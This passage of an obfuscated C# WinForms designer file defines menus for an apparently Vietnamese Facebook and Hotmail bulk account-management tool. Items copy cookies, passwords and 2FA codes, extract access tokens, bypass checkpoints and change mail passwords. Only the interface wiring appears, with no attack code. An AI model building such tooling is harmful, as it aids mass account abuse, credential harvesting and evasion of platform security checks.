            this.A21D630E.Image = ((System.Drawing.Image)(resources.GetObject("A21D630E.Image")));
            this.A21D630E.Name = "A21D630E";
            this.A21D630E.Size = new System.Drawing.Size(179, 22);
            this.A21D630E.Text = "Cookie";
            this.A21D630E.Click += new System.EventHandler(this.A9030310);
            // 
            // toolStripMenuItem_9
            // 
            this.toolStripMenuItem_9.Image = ((System.Drawing.Image)(resources.GetObject("toolStripMenuItem_9.Image")));
            this.toolStripMenuItem_9.Name = "toolStripMenuItem_9";
            this.toolStripMenuItem_9.Size = new System.Drawing.Size(179, 22);
            this.toolStripMenuItem_9.Text = "Email|Pass Email";
            this.toolStripMenuItem_9.Click += new System.EventHandler(this.B62E7A1D);
            // 
            // D538FAB6
            // 
            this.D538FAB6.Image = ((System.Drawing.Image)(resources.GetObject("D538FAB6.Image")));
            this.D538FAB6.Name = "D538FAB6";
            this.D538FAB6.Size = new System.Drawing.Size(179, 22);
            this.D538FAB6.Text = "Pass Mail";
            this.D538FAB6.Click += new System.EventHandler(this.D538FAB6_Click);
            // 
            // E8BD0380
            // 
            this.E8BD0380.Image = ((System.Drawing.Image)(resources.GetObject("E8BD0380.Image")));
            this.E8BD0380.Name = "E8BD0380";
            this.E8BD0380.Size = new System.Drawing.Size(179, 22);
            this.E8BD0380.Text = "Email|Mailkp";
            this.E8BD0380.Click += new System.EventHandler(this.E8BD0380_Click);
            // 
            // toolStripMenuItem17
            // 
            this.toolStripMenuItem17.Image = ((System.Drawing.Image)(resources.GetObject("toolStripMenuItem17.Image")));
            this.toolStripMenuItem17.Name = "toolStripMenuItem17";
            this.toolStripMenuItem17.Size = new System.Drawing.Size(179, 22);
            this.toolStripMenuItem17.Text = "OAuth2";
            this.toolStripMenuItem17.Click += new System.EventHandler(this.toolStripMenuItem17_Click);
            // 
            // BB26060A
            // 
            this.BB26060A.Image = ((System.Drawing.Image)(resources.GetObject("BB26060A.Image")));
            this.BB26060A.Name = "BB26060A";
            this.BB26060A.Size = new System.Drawing.Size(179, 22);
            this.BB26060A.Text = "Mã 2FA";
            this.BB26060A.Click += new System.EventHandler(this.A4BF0C12);
            // 
            // useragentToolStripMenuItem
            // 
            this.useragentToolStripMenuItem.Image = ((System.Drawing.Image)(resources.GetObject("useragentToolStripMenuItem.Image")));
            this.useragentToolStripMenuItem.Name = "useragentToolStripMenuItem";
            this.useragentToolStripMenuItem.Size = new System.Drawing.Size(179, 22);
            this.useragentToolStripMenuItem.Text = "Useragent";
            this.useragentToolStripMenuItem.Click += new System.EventHandler(this.DD144D99);
            // 
            // proxyToolStripMenuItem
            // 
            this.proxyToolStripMenuItem.Image = ((System.Drawing.Image)(resources.GetObject("proxyToolStripMenuItem.Image")));
            this.proxyToolStripMenuItem.Name = "proxyToolStripMenuItem";
            this.proxyToolStripMenuItem.Size = new System.Drawing.Size(179, 22);
            this.proxyToolStripMenuItem.Text = "Proxy";
            this.proxyToolStripMenuItem.Click += new System.EventHandler(this.C0B48CA2);
            // 
            // D407A816
            // 
            this.D407A816.Image = ((System.Drawing.Image)(resources.GetObject("D407A816.Image")));
            this.D407A816.Name = "D407A816";
            this.D407A816.Size = new System.Drawing.Size(179, 22);
            this.D407A816.Text = "Ghi chú";
            this.D407A816.Click += new System.EventHandler(this.C39EEC99);
            // 
            // toolStripMenuItem_12
            // 
            this.toolStripMenuItem_12.Image = ((System.Drawing.Image)(resources.GetObject("toolStripMenuItem_12.Image")));
            this.toolStripMenuItem_12.Name = "toolStripMenuItem_12";
            this.toolStripMenuItem_12.Size = new System.Drawing.Size(179, 22);
            this.toolStripMenuItem_12.Text = "Ngày sinh";
            this.toolStripMenuItem_12.Click += new System.EventHandler(this.toolStripMenuItem_12_Click);
            // 
            // BE915C0A
            // 
            this.BE915C0A.Image = ((System.Drawing.Image)(resources.GetObject("BE915C0A.Image")));
            this.BE915C0A.Name = "BE915C0A";
            this.BE915C0A.Size = new System.Drawing.Size(179, 22);
            this.BE915C0A.Text = "Mail khôi phục";
            this.BE915C0A.Click += new System.EventHandler(this.BC3E822F);
            // 
            // E2307386
            // 
            this.E2307386.Image = ((System.Drawing.Image)(resources.GetObject("E2307386.Image")));
            this.E2307386.Name = "E2307386";
            this.E2307386.Size = new System.Drawing.Size(179, 22);
            this.E2307386.Text = "Pass mail khôi phục";
            this.E2307386.Click += new System.EventHandler(this.E2307386_Click);
            // 
            // phoneToolStripMenuItem
            // 
            this.phoneToolStripMenuItem.Image = ((System.Drawing.Image)(resources.GetObject("phoneToolStripMenuItem.Image")));
            this.phoneToolStripMenuItem.Name = "phoneToolStripMenuItem";
            this.phoneToolStripMenuItem.Size = new System.Drawing.Size(179, 22);
            this.phoneToolStripMenuItem.Text = "Phone";
            this.phoneToolStripMenuItem.Click += new System.EventHandler(this.FAA31236);
            // 
            // toolStripMenuItem11
            // 
            this.toolStripMenuItem11.Image = ((System.Drawing.Image)(resources.GetObject("toolStripMenuItem11.Image")));
            this.toolStripMenuItem11.Name = "toolStripMenuItem11";
            this.toolStripMenuItem11.Size = new System.Drawing.Size(179, 22);
            this.toolStripMenuItem11.Text = "Tình trạng";
            this.toolStripMenuItem11.Click += new System.EventHandler(this.toolStripMenuItem11_Click);
            // 
            // D6BBF4A9
            // 
            this.D6BBF4A9.Image = ((System.Drawing.Image)(resources.GetObject("D6BBF4A9.Image")));
            this.D6BBF4A9.Name = "D6BBF4A9";
            this.D6BBF4A9.Size = new System.Drawing.Size(179, 22);
            this.D6BBF4A9.Text = "Fb Block";
            this.D6BBF4A9.Click += new System.EventHandler(this.E60A5ABD);
            // 
            // E7300EAD
            // 
            this.E7300EAD.Image = ((System.Drawing.Image)(resources.GetObject("E7300EAD.Image")));
            this.E7300EAD.Name = "E7300EAD";
            this.E7300EAD.Size = new System.Drawing.Size(200, 22);
            this.E7300EAD.Text = "Chuyển thư mục";
            this.E7300EAD.Click += new System.EventHandler(this.E38600A7);
            this.E7300EAD.MouseEnter += new System.EventHandler(this.E7300EAD_MouseEnter);
            // 
            // databaseToolStripMenuItem
            // 
            this.databaseToolStripMenuItem.DropDownItems.AddRange(new System.Windows.Forms.ToolStripItem[] {
            this.toolStripMenuItem_32,
            this.A62C6C04});
            this.databaseToolStripMenuItem.Image = ((System.Drawing.Image)(resources.GetObject("databaseToolStripMenuItem.Image")));
            this.databaseToolStripMenuItem.Name = "databaseToolStripMenuItem";
            this.databaseToolStripMenuItem.Size = new System.Drawing.Size(200, 22);
            this.databaseToolStripMenuItem.Text = "Database (ẩn)";
            // 
            // toolStripMenuItem_32
            // 
            this.toolStripMenuItem_32.Name = "toolStripMenuItem_32";
            this.toolStripMenuItem_32.Size = new System.Drawing.Size(229, 22);
            this.toolStripMenuItem_32.Text = "Khôi phục mật khẩu trước đó";
            this.toolStripMenuItem_32.Click += new System.EventHandler(this.toolStripMenuItem_32_Click);
            // 
            // A62C6C04
            // 
            this.A62C6C04.Name = "A62C6C04";
            this.A62C6C04.Size = new System.Drawing.Size(229, 22);
            this.A62C6C04.Text = "Khôi phục email trước đó";
            this.A62C6C04.Click += new System.EventHandler(this.A62C6C04_Click);
            // 
            // mnuChucNang
            // 
            this.mnuChucNang.DropDownItems.AddRange(new System.Windows.Forms.ToolStripItem[] {
            this.lToolStripMenuItem,
            this.locTrungToolStripMenuItem,
            this.toolStripMenuItem_24,
            this.taoShortcutChromeToolStripMenuItem,
            this.A22827B7,
            this.AB393609,
            this.toolStripMenuItem_14,
            this.toolStripMenuItem_19,
            this.DE0C6198,
            this.C30AD5A6,
            this.DF2154B8,
            this.CD201B2E,
            this.dDToolStripMenuItem,
            this.toolStripMenuItem_21,
            this.DC298CBF,
            this.CC8ACD25});
            this.mnuChucNang.Image = ((System.Drawing.Image)(resources.GetObject("mnuChucNang.Image")));
            this.mnuChucNang.Name = "mnuChucNang";
            this.mnuChucNang.Size = new System.Drawing.Size(200, 22);
            this.mnuChucNang.Text = "Chức năng";
            // 
            // lToolStripMenuItem
            // 
            this.lToolStripMenuItem.Image = ((System.Drawing.Image)(resources.GetObject("lToolStripMenuItem.Image")));
            this.lToolStripMenuItem.Name = "lToolStripMenuItem";
            this.lToolStripMenuItem.Size = new System.Drawing.Size(265, 22);
            this.lToolStripMenuItem.Text = "Lọc tài khoản theo Uid";
            this.lToolStripMenuItem.Click += new System.EventHandler(this.lToolStripMenuItem_Click);
            // 
            // locTrungToolStripMenuItem
            // 
            this.locTrungToolStripMenuItem.Image = ((System.Drawing.Image)(resources.GetObject("locTrungToolStripMenuItem.Image")));
            this.locTrungToolStripMenuItem.Name = "locTrungToolStripMenuItem";
            this.locTrungToolStripMenuItem.Size = new System.Drawing.Size(265, 22);
            this.locTrungToolStripMenuItem.Text = "Lọc tài khoản trùng nhau";
            this.locTrungToolStripMenuItem.Click += new System.EventHandler(this.FFBE1797);
            // 
            // toolStripMenuItem_24
            // 
            this.toolStripMenuItem_24.Image = ((System.Drawing.Image)(resources.GetObject("toolStripMenuItem_24.Image")));
            this.toolStripMenuItem_24.Name = "toolStripMenuItem_24";
            this.toolStripMenuItem_24.Size = new System.Drawing.Size(265, 22);
            this.toolStripMenuItem_24.Text = "Xóa tài khoản trùng nhau";
            this.toolStripMenuItem_24.Click += new System.EventHandler(this.E99AD49E);
            // 
            // taoShortcutChromeToolStripMenuItem
            // 
            this.taoShortcutChromeToolStripMenuItem.Image = ((System.Drawing.Image)(resources.GetObject("taoShortcutChromeToolStripMenuItem.Image")));
            this.taoShortcutChromeToolStripMenuItem.Name = "taoShortcutChromeToolStripMenuItem";
            this.taoShortcutChromeToolStripMenuItem.Size = new System.Drawing.Size(265, 22);
            this.taoShortcutChromeToolStripMenuItem.Text = "Tạo Shortcut Chrome";
            this.taoShortcutChromeToolStripMenuItem.Click += new System.EventHandler(this.EA33C70B);
            // 
            // A22827B7
            // 
            this.A22827B7.Image = ((System.Drawing.Image)(resources.GetObject("A22827B7.Image")));
            this.A22827B7.Name = "A22827B7";
            this.A22827B7.Size = new System.Drawing.Size(265, 22);
            this.A22827B7.Text = "Gán kịch bản (ẩn)";
            this.A22827B7.Visible = false;
            this.A22827B7.Click += new System.EventHandler(this.BC03999C);
            // 
            // AB393609
            // 
            this.AB393609.Image = ((System.Drawing.Image)(resources.GetObject("AB393609.Image")));
            this.AB393609.Name = "AB393609";
            this.AB393609.Size = new System.Drawing.Size(265, 22);
            this.AB393609.Text = "Check name VN";
            this.AB393609.Click += new System.EventHandler(this.AB393609_Click);
            // 
            // toolStripMenuItem_14
            // 
            this.toolStripMenuItem_14.Image = ((System.Drawing.Image)(resources.GetObject("toolStripMenuItem_14.Image")));
            this.toolStripMenuItem_14.Name = "toolStripMenuItem_14";
            this.toolStripMenuItem_14.Size = new System.Drawing.Size(265, 22);
            this.toolStripMenuItem_14.Text = "Tải xuống avatar";
            this.toolStripMenuItem_14.Click += new System.EventHandler(this.toolStripMenuItem_14_Click);
            // 
            // toolStripMenuItem_19
            // 
            this.toolStripMenuItem_19.Image = ((System.Drawing.Image)(resources.GetObject("toolStripMenuItem_19.Image")));
            this.toolStripMenuItem_19.Name = "toolStripMenuItem_19";
            this.toolStripMenuItem_19.Size = new System.Drawing.Size(265, 22);
            this.toolStripMenuItem_19.Text = "Khôi phục mật khẩu";
            this.toolStripMenuItem_19.Click += new System.EventHandler(this.BC2D0F23);
            // 
            // DE0C6198
            // 
            this.DE0C6198.Image = ((System.Drawing.Image)(resources.GetObject("DE0C6198.Image")));
            this.DE0C6198.Name = "DE0C6198";
            this.DE0C6198.Size = new System.Drawing.Size(265, 22);
            this.DE0C6198.Text = "Mở form quản lý tin nhắn";
            this.DE0C6198.Click += new System.EventHandler(this.A18CC610);
            // 
            // C30AD5A6
            // 
            this.C30AD5A6.Image = ((System.Drawing.Image)(resources.GetObject("C30AD5A6.Image")));
            this.C30AD5A6.Name = "C30AD5A6";
            this.C30AD5A6.Size = new System.Drawing.Size(265, 22);
            this.C30AD5A6.Text = "Check country từ location";
            this.C30AD5A6.Click += new System.EventHandler(this.D627ADA5);
            // 
            // DF2154B8
            // 
            this.DF2154B8.Image = ((System.Drawing.Image)(resources.GetObject("DF2154B8.Image")));
            this.DF2154B8.Name = "DF2154B8";
            this.DF2154B8.Size = new System.Drawing.Size(265, 22);
            this.DF2154B8.Text = "Export data acc";
            this.DF2154B8.Click += new System.EventHandler(this.DF2154B8_Click);
            // 
            // CD201B2E
            // 
            this.CD201B2E.Image = ((System.Drawing.Image)(resources.GetObject("CD201B2E.Image")));
            this.CD201B2E.Name = "CD201B2E";
            this.CD201B2E.Size = new System.Drawing.Size(265, 22);
            this.CD201B2E.Text = "Import data acc";
            this.CD201B2E.Click += new System.EventHandler(this.CD201B2E_Click);
            // 
            // dDToolStripMenuItem
            // 
            this.dDToolStripMenuItem.Image = ((System.Drawing.Image)(resources.GetObject("dDToolStripMenuItem.Image")));
            this.dDToolStripMenuItem.Name = "dDToolStripMenuItem";
            this.dDToolStripMenuItem.Size = new System.Drawing.Size(265, 22);
            this.dDToolStripMenuItem.Text = "Giải phóng dung lượng";
            this.dDToolStripMenuItem.Click += new System.EventHandler(this.AF8083A1);
            // 
            // toolStripMenuItem_21
            // 
            this.toolStripMenuItem_21.Image = ((System.Drawing.Image)(resources.GetObject("toolStripMenuItem_21.Image")));
            this.toolStripMenuItem_21.Name = "toolStripMenuItem_21";
            this.toolStripMenuItem_21.Size = new System.Drawing.Size(265, 22);
            this.toolStripMenuItem_21.Text = "Giải phóng dung lượng + Shutdown";
            this.toolStripMenuItem_21.Click += new System.EventHandler(this.toolStripMenuItem_21_Click);
            // 
            // DC298CBF
            // 
            this.DC298CBF.Image = ((System.Drawing.Image)(resources.GetObject("DC298CBF.Image")));
            this.DC298CBF.Name = "DC298CBF";
            this.DC298CBF.Size = new System.Drawing.Size(265, 22);
            this.DC298CBF.Text = "Chức năng ẩn";
            this.DC298CBF.Visible = false;
            // 
            // CC8ACD25
            // 
            this.CC8ACD25.Image = ((System.Drawing.Image)(resources.GetObject("CC8ACD25.Image")));
            this.CC8ACD25.Name = "CC8ACD25";
            this.CC8ACD25.Size = new System.Drawing.Size(265, 22);
            this.CC8ACD25.Text = "Compare Email";
            this.CC8ACD25.Click += new System.EventHandler(this.CC8ACD25_Click);
            // 
            // chToolStripMenuItem
            // 
            this.chToolStripMenuItem.DropDownItems.AddRange(new System.Windows.Forms.ToolStripItem[] {
            this.getTokenEAAAAToolStripMenuItem,
            this.toolStripMenuItem_36,
            this.E8ACD61B,
            this.toolStripMenuItem_34,
            this.A5939A2E,
            this.toolStripMenuItem6,
            this.EF3483BD,
            this.toolStripMenuItem_37});
            this.chToolStripMenuItem.Image = ((System.Drawing.Image)(resources.GetObject("chToolStripMenuItem.Image")));
            this.chToolStripMenuItem.Name = "chToolStripMenuItem";
            this.chToolStripMenuItem.Size = new System.Drawing.Size(200, 22);
            this.chToolStripMenuItem.Text = "Chức năng vip (ẩn)";
            // 
            // getTokenEAAAAToolStripMenuItem
            // 
            this.getTokenEAAAAToolStripMenuItem.DropDownItems.AddRange(new System.Windows.Forms.ToolStripItem[] {
            this.eAAAAToolStripMenuItem,
            this.E9339326,
            this.eAABsToolStripMenuItem});
            this.getTokenEAAAAToolStripMenuItem.Name = "getTokenEAAAAToolStripMenuItem";
            this.getTokenEAAAAToolStripMenuItem.Size = new System.Drawing.Size(176, 22);
            this.getTokenEAAAAToolStripMenuItem.Text = "Get Token";
            this.getTokenEAAAAToolStripMenuItem.Click += new System.EventHandler(this.D6BC489D);
            // 
            // eAAAAToolStripMenuItem
            // 
            this.eAAAAToolStripMenuItem.Name = "eAAAAToolStripMenuItem";
            this.eAAAAToolStripMenuItem.Size = new System.Drawing.Size(112, 22);
            this.eAAAAToolStripMenuItem.Text = "EAAAA";
            this.eAAAAToolStripMenuItem.Click += new System.EventHandler(this.eAAAAToolStripMenuItem_Click);
            // 
            // E9339326
            // 
            this.E9339326.Name = "E9339326";
            this.E9339326.Size = new System.Drawing.Size(112, 22);
            this.E9339326.Text = "EAAG";
            this.E9339326.Click += new System.EventHandler(this.D8272327);
            // 
            // eAABsToolStripMenuItem
            // 
            this.eAABsToolStripMenuItem.Name = "eAABsToolStripMenuItem";
            this.eAABsToolStripMenuItem.Size = new System.Drawing.Size(112, 22);
            this.eAABsToolStripMenuItem.Text = "EAABs";
            this.eAABsToolStripMenuItem.Click += new System.EventHandler(this.eAABsToolStripMenuItem_Click);
            // 
            // toolStripMenuItem_36
            // 
            this.toolStripMenuItem_36.Name = "toolStripMenuItem_36";
            this.toolStripMenuItem_36.Size = new System.Drawing.Size(176, 22);
            this.toolStripMenuItem_36.Text = "Bật 2FA";
            this.toolStripMenuItem_36.Click += new System.EventHandler(this.toolStripMenuItem_36_Click);
            // 
            // E8ACD61B
            // 
            this.E8ACD61B.Name = "E8ACD61B";
            this.E8ACD61B.Size = new System.Drawing.Size(176, 22);
            this.E8ACD61B.Text = "Tạo Page,  Follow";
            this.E8ACD61B.Click += new System.EventHandler(this.AD13EA1E);
            // 
            // toolStripMenuItem_34
            // 
            this.toolStripMenuItem_34.Name = "toolStripMenuItem_34";
            this.toolStripMenuItem_34.Size = new System.Drawing.Size(176, 22);
            this.toolStripMenuItem_34.Text = "Tải ảnh từ nhóm fb";
            this.toolStripMenuItem_34.Click += new System.EventHandler(this.toolStripMenuItem_34_Click);
            // 
            // A5939A2E
            // 
            this.A5939A2E.Name = "A5939A2E";
            this.A5939A2E.Size = new System.Drawing.Size(176, 22);
            this.A5939A2E.Text = "Get Page Profile";
            this.A5939A2E.Click += new System.EventHandler(this.A5939A2E_Click);
            // 
            // toolStripMenuItem6
            // 
            this.toolStripMenuItem6.DropDownItems.AddRange(new System.Windows.Forms.ToolStripItem[] {
            this.D10166B4,
            this.toolStripMenuItem8});
            this.toolStripMenuItem6.Name = "toolStripMenuItem6";
            this.toolStripMenuItem6.Size = new System.Drawing.Size(176, 22);
            this.toolStripMenuItem6.Text = "Copy data acc";
            this.toolStripMenuItem6.Click += new System.EventHandler(this.toolStripMenuItem6_Click);
            // 
            // D10166B4
            // 
            this.D10166B4.Name = "D10166B4";
            this.D10166B4.Size = new System.Drawing.Size(106, 22);
            this.D10166B4.Text = "Sqlite";
            this.D10166B4.Click += new System.EventHandler(this.D10166B4_Click);
            // 
            // toolStripMenuItem8
            // 
            this.toolStripMenuItem8.Name = "toolStripMenuItem8";
            this.toolStripMenuItem8.Size = new System.Drawing.Size(106, 22);
            this.toolStripMenuItem8.Text = "Mysql";
            this.toolStripMenuItem8.Click += new System.EventHandler(this.DA17F2B9);
            // 
            // EF3483BD
            // 
            this.EF3483BD.DropDownItems.AddRange(new System.Windows.Forms.ToolStripItem[] {
            this.toolStripMenuItem5,
            this.toolStripMenuItem4});
            this.EF3483BD.Name = "EF3483BD";
            this.EF3483BD.Size = new System.Drawing.Size(176, 22);
            this.EF3483BD.Text = "Paste data acc";
            this.EF3483BD.Click += new System.EventHandler(this.D1A5DCB4);
            // 
            // toolStripMenuItem5
            // 
            this.toolStripMenuItem5.Name = "toolStripMenuItem5";
            this.toolStripMenuItem5.Size = new System.Drawing.Size(106, 22);
            this.toolStripMenuItem5.Text = "Sqlite";
            this.toolStripMenuItem5.Click += new System.EventHandler(this.toolStripMenuItem5_Click);
            // 
            // toolStripMenuItem4
            // 
            this.toolStripMenuItem4.Name = "toolStripMenuItem4";
            this.toolStripMenuItem4.Size = new System.Drawing.Size(106, 22);
            this.toolStripMenuItem4.Text = "Mysql";
            this.toolStripMenuItem4.Click += new System.EventHandler(this.toolStripMenuItem4_Click);
            // 
            // toolStripMenuItem_37
            // 
            this.toolStripMenuItem_37.Name = "toolStripMenuItem_37";
            this.toolStripMenuItem_37.Size = new System.Drawing.Size(176, 22);
            this.toolStripMenuItem_37.Text = "Kích hoạt Page vhh";
            this.toolStripMenuItem_37.Click += new System.EventHandler(this.toolStripMenuItem_37_Click);
            // 
            // FD8D7991
            // 
            this.FD8D7991.DropDownItems.AddRange(new System.Windows.Forms.ToolStripItem[] {
            this.loginHotmailToolStripMenuItem,
            this.toolStripMenuItem_22,
            this.toolStripMenuItem_23,
            this.E4A6C2B5});
            this.FD8D7991.Image = ((System.Drawing.Image)(resources.GetObject("FD8D7991.Image")));
            this.FD8D7991.Name = "FD8D7991";
            this.FD8D7991.Size = new System.Drawing.Size(200, 22);
            this.FD8D7991.Text = "Hotmail";
            // 
            // loginHotmailToolStripMenuItem
            // 
            this.loginHotmailToolStripMenuItem.Name = "loginHotmailToolStripMenuItem";
            this.loginHotmailToolStripMenuItem.Size = new System.Drawing.Size(189, 22);
            this.loginHotmailToolStripMenuItem.Text = "Login hotmail";
            this.loginHotmailToolStripMenuItem.Click += new System.EventHandler(this.E2929D00);
            // 
            // toolStripMenuItem_22
            // 
            this.toolStripMenuItem_22.Name = "toolStripMenuItem_22";
            this.toolStripMenuItem_22.Size = new System.Drawing.Size(189, 22);
            this.toolStripMenuItem_22.Text = "Đổi mật khẩu hotmail";
            this.toolStripMenuItem_22.Click += new System.EventHandler(this.AB92559F);
            // 
            // toolStripMenuItem_23
            // 
            this.toolStripMenuItem_23.Name = "toolStripMenuItem_23";
            this.toolStripMenuItem_23.Size = new System.Drawing.Size(189, 22);
            this.toolStripMenuItem_23.Text = "Thêm mail khôi phục";
            this.toolStripMenuItem_23.Click += new System.EventHandler(this.toolStripMenuItem_23_Click);
            // 
            // E4A6C2B5
            // 
            this.E4A6C2B5.DropDownItems.AddRange(new System.Windows.Forms.ToolStripItem[] {
            this.toolStripMenuItem_39,
            this.toolStripMenuItem19});
            this.E4A6C2B5.Name = "E4A6C2B5";
            this.E4A6C2B5.Size = new System.Drawing.Size(189, 22);
            this.E4A6C2B5.Text = "Enable OAuth2";
            // 
            // toolStripMenuItem_39
            // 
            this.toolStripMenuItem_39.Name = "toolStripMenuItem_39";
            this.toolStripMenuItem_39.Size = new System.Drawing.Size(136, 22);
            this.toolStripMenuItem_39.Text = "Mở chrome";
            this.toolStripMenuItem_39.Click += new System.EventHandler(this.toolStripMenuItem_39_Click);
            // 
            // toolStripMenuItem19
            // 
            this.toolStripMenuItem19.Name = "toolStripMenuItem19";
            this.toolStripMenuItem19.Size = new System.Drawing.Size(136, 22);
            this.toolStripMenuItem19.Text = "Chạy ẩn";
            this.toolStripMenuItem19.Click += new System.EventHandler(this.toolStripMenuItem19_Click);
            // 
            // profileToolStripMenuItem
            // 
            this.profileToolStripMenuItem.DropDownItems.AddRange(new System.Windows.Forms.ToolStripItem[] {
            this.F383648F,
            this.toolStripMenuItem_10,
            this.donDepProfileToolStripMenuItem,
            this.toolStripMenuItem_15,
            this.C396F210});
            this.profileToolStripMenuItem.Image = ((System.Drawing.Image)(resources.GetObject("profileToolStripMenuItem.Image")));
            this.profileToolStripMenuItem.Name = "profileToolStripMenuItem";
            this.profileToolStripMenuItem.Size = new System.Drawing.Size(200, 22);
            this.profileToolStripMenuItem.Text = "Profile Chrome";
            // 
            // F383648F
            // 
            this.F383648F.Image = ((System.Drawing.Image)(resources.GetObject("F383648F.Image")));
            this.F383648F.Name = "F383648F";
            this.F383648F.Size = new System.Drawing.Size(167, 22);
            this.F383648F.Text = "Check profile";
            this.F383648F.Click += new System.EventHandler(this.F383648F_Click);
            // 
            // toolStripMenuItem_10
            // 
            this.toolStripMenuItem_10.Image = ((System.Drawing.Image)(resources.GetObject("toolStripMenuItem_10.Image")));
            this.toolStripMenuItem_10.Name = "toolStripMenuItem_10";
            this.toolStripMenuItem_10.Size = new System.Drawing.Size(167, 22);
            this.toolStripMenuItem_10.Text = "Xóa profile";
            this.toolStripMenuItem_10.Click += new System.EventHandler(this.CD9E1A2F);
            // 
            // donDepProfileToolStripMenuItem
            // 
            this.donDepProfileToolStripMenuItem.Image = ((System.Drawing.Image)(resources.GetObject("donDepProfileToolStripMenuItem.Image")));
            this.donDepProfileToolStripMenuItem.Name = "donDepProfileToolStripMenuItem";
            this.donDepProfileToolStripMenuItem.Size = new System.Drawing.Size(167, 22);
            this.donDepProfileToolStripMenuItem.Text = "Dọn dẹp profile";
            this.donDepProfileToolStripMenuItem.Click += new System.EventHandler(this.BF3ED1B2);
            // 
            // toolStripMenuItem_15
            // 
            this.toolStripMenuItem_15.Image = ((System.Drawing.Image)(resources.GetObject("toolStripMenuItem_15.Image")));
            this.toolStripMenuItem_15.Name = "toolStripMenuItem_15";
            this.toolStripMenuItem_15.Size = new System.Drawing.Size(167, 22);
            this.toolStripMenuItem_15.Text = "Xóa Cache Profile";
            this.toolStripMenuItem_15.Click += new System.EventHandler(this.toolStripMenuItem_15_Click);
            // 
            // C396F210
            // 
            this.C396F210.Image = ((System.Drawing.Image)(resources.GetObject("C396F210.Image")));
            this.C396F210.Name = "C396F210";
            this.C396F210.Size = new System.Drawing.Size(167, 22);
            this.C396F210.Text = "Copy Profile";
            this.C396F210.Click += new System.EventHandler(this.D2256E1D);
            // 
            // dataBackupGroupToolStripMenuItem
            // 
            this.dataBackupGroupToolStripMenuItem.DropDownItems.AddRange(new System.Windows.Forms.ToolStripItem[] {
            this.backupGroupToolStripMenuItem,
            this.FCB980A8,
            this.toolStripMenuItem_35,
            this.A826D03E});
            this.dataBackupGroupToolStripMenuItem.Image = ((System.Drawing.Image)(resources.GetObject("dataBackupGroupToolStripMenuItem.Image")));
            this.dataBackupGroupToolStripMenuItem.Name = "dataBackupGroupToolStripMenuItem";
            this.dataBackupGroupToolStripMenuItem.Size = new System.Drawing.Size(200, 22);
            this.dataBackupGroupToolStripMenuItem.Text = "Data Backup Group (ẩn)";
            // 
            // backupGroupToolStripMenuItem
            // 
            this.backupGroupToolStripMenuItem.Name = "backupGroupToolStripMenuItem";
            this.backupGroupToolStripMenuItem.Size = new System.Drawing.Size(168, 22);
            this.backupGroupToolStripMenuItem.Text = "Backup group";
            this.backupGroupToolStripMenuItem.Click += new System.EventHandler(this.backupGroupToolStripMenuItem_Click);
            // 
            // FCB980A8
            // 
            this.FCB980A8.Name = "FCB980A8";
            this.FCB980A8.Size = new System.Drawing.Size(168, 22);
            this.FCB980A8.Text = "Check data group";
            this.FCB980A8.Click += new System.EventHandler(this.C287C599);
            // 
            // toolStripMenuItem_35
            // 
            this.toolStripMenuItem_35.Name = "toolStripMenuItem_35";
            this.toolStripMenuItem_35.Size = new System.Drawing.Size(168, 22);
            this.toolStripMenuItem_35.Text = "Xóa data group";
            this.toolStripMenuItem_35.Click += new System.EventHandler(this.B4163C81);
            // 
            // A826D03E
            // 
            this.A826D03E.Name = "A826D03E";
            this.A826D03E.Size = new System.Drawing.Size(168, 22);
            this.A826D03E.Text = "Mở form quản lý";
            this.A826D03E.Click += new System.EventHandler(this.A826D03E_Click);
            // 
            // giaiCheckpointToolStripMenuItem
            // 
            this.giaiCheckpointToolStripMenuItem.DropDownItems.AddRange(new System.Windows.Forms.ToolStripItem[] {
            this.toolStripMenuItem_20,
            this.toolStripMenuItem_33});
            this.giaiCheckpointToolStripMenuItem.Image = ((System.Drawing.Image)(resources.GetObject("giaiCheckpointToolStripMenuItem.Image")));
            this.giaiCheckpointToolStripMenuItem.Name = "giaiCheckpointToolStripMenuItem";
            this.giaiCheckpointToolStripMenuItem.Size = new System.Drawing.Size(200, 22);
            this.giaiCheckpointToolStripMenuItem.Text = "Giải Checkpoint";
            // 
            // toolStripMenuItem_20
            // 
            this.toolStripMenuItem_20.DropDownItems.AddRange(new System.Windows.Forms.ToolStripItem[] {
            this.D8A23C2F,
            this.toolStripMenuItem18});
            this.toolStripMenuItem_20.Name = "toolStripMenuItem_20";
            this.toolStripMenuItem_20.Size = new System.Drawing.Size(92, 22);
            this.toolStripMenuItem_20.Text = "282";
            // 
            // D8A23C2F
            // 
            this.D8A23C2F.Name = "D8A23C2F";
            this.D8A23C2F.Size = new System.Drawing.Size(209, 22);
            this.D8A23C2F.Text = "Mở chrome để lấy cookie";
            this.D8A23C2F.Click += new System.EventHandler(this.D8A23C2F_Click);
            // 
            // toolStripMenuItem18
            // 
            this.toolStripMenuItem18.Name = "toolStripMenuItem18";
            this.toolStripMenuItem18.Size = new System.Drawing.Size(209, 22);
            this.toolStripMenuItem18.Text = "Dùng cookie lưu trên tool";
            this.toolStripMenuItem18.Click += new System.EventHandler(this.toolStripMenuItem18_Click);
            // 
            // toolStripMenuItem_33
            // 
            this.toolStripMenuItem_33.DropDownItems.AddRange(new System.Windows.Forms.ToolStripItem[] {
            this.FFB00A1A,
            this.toolStripMenuItem_38});
            this.toolStripMenuItem_33.Name = "toolStripMenuItem_33";
            this.toolStripMenuItem_33.Size = new System.Drawing.Size(92, 22);
            this.toolStripMenuItem_33.Text = "956";
            // 
            // FFB00A1A
            // 
            this.FFB00A1A.Name = "FFB00A1A";
            this.FFB00A1A.Size = new System.Drawing.Size(209, 22);
            this.FFB00A1A.Text = "Mở chrome để lấy cookie";
            this.FFB00A1A.Click += new System.EventHandler(this.FFB00A1A_Click);
            // 
            // toolStripMenuItem_38
            // 
            this.toolStripMenuItem_38.Name = "toolStripMenuItem_38";
            this.toolStripMenuItem_38.Size = new System.Drawing.Size(209, 22);
            this.toolStripMenuItem_38.Text = "Dùng cookie lưu trên tool";
            this.toolStripMenuItem_38.Click += new System.EventHandler(this.toolStripMenuItem_38_Click);
            // 
            // toolStripMenuItem_6
            // 
            this.toolStripMenuItem_6.Image = ((System.Drawing.Image)(resources.GetObject("toolStripMenuItem_6.Image")));
            this.toolStripMenuItem_6.Name = "toolStripMenuItem_6";
            this.toolStripMenuItem_6.Size = new System.Drawing.Size(200, 22);
            this.toolStripMenuItem_6.Text = "Tải lại danh sách";
            this.toolStripMenuItem_6.Click += new System.EventHandler(this.toolStripMenuItem_6_Click);
            // 
            // getTokenEAAAAUToolStripMenuItem
            // 
